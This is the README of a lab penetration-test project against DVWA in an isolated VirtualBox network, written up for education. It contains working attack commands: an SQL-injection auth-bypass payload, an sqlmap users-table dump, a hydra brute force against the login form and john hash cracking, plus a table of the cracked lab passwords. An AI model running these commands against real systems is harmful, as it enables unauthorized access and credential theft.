# Project — The Insider Threat
### Web Application Penetration Test

---

## Overview

Black-box web application penetration test conducted against DVWA (Damn Vulnerable Web Application) in an isolated local lab. The assessment models an insider threat scenario — an attacker with internal network access targeting a corporate HR web application.

Five vulnerabilities were identified and exploited across reconnaissance, scanning, exploitation, and post-exploitation phases, resulting in full administrative access and recovery of all user credentials.

---

## Repo Structure

```
insider-threat/
├── README.md
├── report/
│   └── TheInsiderThreat_Report.md
├── writeups/
│   ├── 01_fingerprinting_writeup.md
│   ├── 02_enumeration_writeup.md
│   ├── 03_sqli_writeup.md
│   ├── 04_bruteforce_writeup.md
│   └── 05_hashcracking_writeup.md
└── lab-setup/
    └── dvwa_setup_guide.md
```

---

## Lab Environment

| Component | Details |
|-----------|---------|
| Attacker | Kali Linux 2022.4 — 192.168.56.102 |
| Target | DVWA on Debian Linux 10 — 192.168.56.101 |
| Network | VirtualBox Host-Only (fully isolated) |
| Stack | Apache 2.4.38 + PHP 5.6.40 + MySQL 5.7 |

---

## Tools Used

| Tool | Version | Phase |
|------|---------|-------|
| Whatweb | 0.5.5 | Recon |
| Nikto | 2.1.6 | Recon |
| Gobuster | 3.1.0 | Enumeration |
| OWASP ZAP | 2.12.0 | Scanning |
| Burp Suite | 2022.12 | Exploitation |
| SQLMap | 1.7 | Exploitation |
| Hydra | 9.4 | Exploitation |
| John the Ripper | 1.9 | Post-Exploitation |
| Hashcat | 6.2.6 | Post-Exploitation |

---

## Findings Summary

| ID | Finding | Severity | CVSS |
|----|---------|----------|------|
| F-01 | Web Fingerprinting — Tech Stack Disclosure | Informational | 2.1 |
| F-02 | Hidden Directory & Config File Exposure | Medium | 5.3 |
| F-03 | SQL Injection — Authentication Bypass | Critical | 9.8 |
| F-04 | Brute Force — No Account Lockout | High | 7.5 |
| F-05 | MD5 Hash Extraction & Offline Cracking | Critical | 9.0 |

Overall Risk: CRITICAL

---

## Attack Chain

```
Recon          Whatweb + Nikto — Apache 2.4.38, PHP 5.6.40 identified
     |
Enumeration    Gobuster — /config/config.inc.php — DB credentials exposed
     |
Exploitation   Burp Suite — SQLi payload — auth bypass — admin access
     |
Extraction     SQLMap — users table dumped — 5 MD5 hashes extracted
     |
Post-Exploit   John the Ripper — all 5 hashes cracked in under 3 seconds
     |
Result         Full credential compromise — all accounts owned
```

---

## Writeup Highlights

### Recon — Whatweb + Nikto
```bash
whatweb http://192.168.56.101 -v
nikto -h http://192.168.56.101 -output nikto_scan.txt
```
Revealed: Apache 2.4.38 (EOL), PHP 5.6.40 (EOL), missing security headers, cookies without HttpOnly flag, exposed /config/ directory.

---

### Enumeration — Gobuster
```bash
gobuster dir \
  -u http://192.168.56.101 \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,txt,bak,conf -t 30 \
  -o gobuster_out.txt
```
Discovered /config/config.inc.php (HTTP 200) — database credentials exposed in plaintext.

---

### SQL Injection — Auth Bypass
```
Payload: admin'-- -
Result:  302 redirect to index.php — logged in as admin, no password needed
```
```bash
sqlmap -u 'http://192.168.56.101/vulnerabilities/sqli/?id=1&Submit=Submit' \
  --cookie='PHPSESSID=a8c3f12de901b4;security=low' \
  -D dvwa -T users --dump --batch
```

---

### Brute Force — Hydra
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  192.168.56.101 http-post-form \
  '/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed' \
  -V -t 16
```
Result: admin:password recovered in under 60 seconds.

---

### Hash Cracking — John the Ripper
```bash
john --format=raw-md5 \
  --wordlist=/usr/share/wordlists/rockyou.txt \
  hashes.txt
```
All 5 MD5 hashes cracked in 2 seconds.

| Username | Password |
|----------|---------|
| admin | password |
| gordonb | abc123 |
| 1337 | charley |
| pablo | letmein |
| smithy | password |

---

## Key Takeaways

- Parameterized queries completely prevent SQL Injection — string concatenation in SQL is never acceptable
- bcrypt vs MD5 — 800M hashes/sec vs 1,200/sec — algorithm choice is everything
- MFA renders brute force irrelevant regardless of password strength
- Config files in the web root are one of the most common and impactful misconfigurations
- Defence in depth — no single control is sufficient, every layer matters

---

## Ethics and Legal Disclaimer

All activities in this project were performed exclusively in an isolated local lab environment using DVWA (Damn Vulnerable Web Application) — software designed for security education. No real systems, networks, or user data were involved at any stage.

This repository contains writeups, methodology documentation, and findings reports only. Working exploit scripts, attack payloads, weaponised tools, and automation code produced during this project are intentionally not published here for ethical and legal reasons.

---

## Author
**@kayShahbaaz (kayn0x)**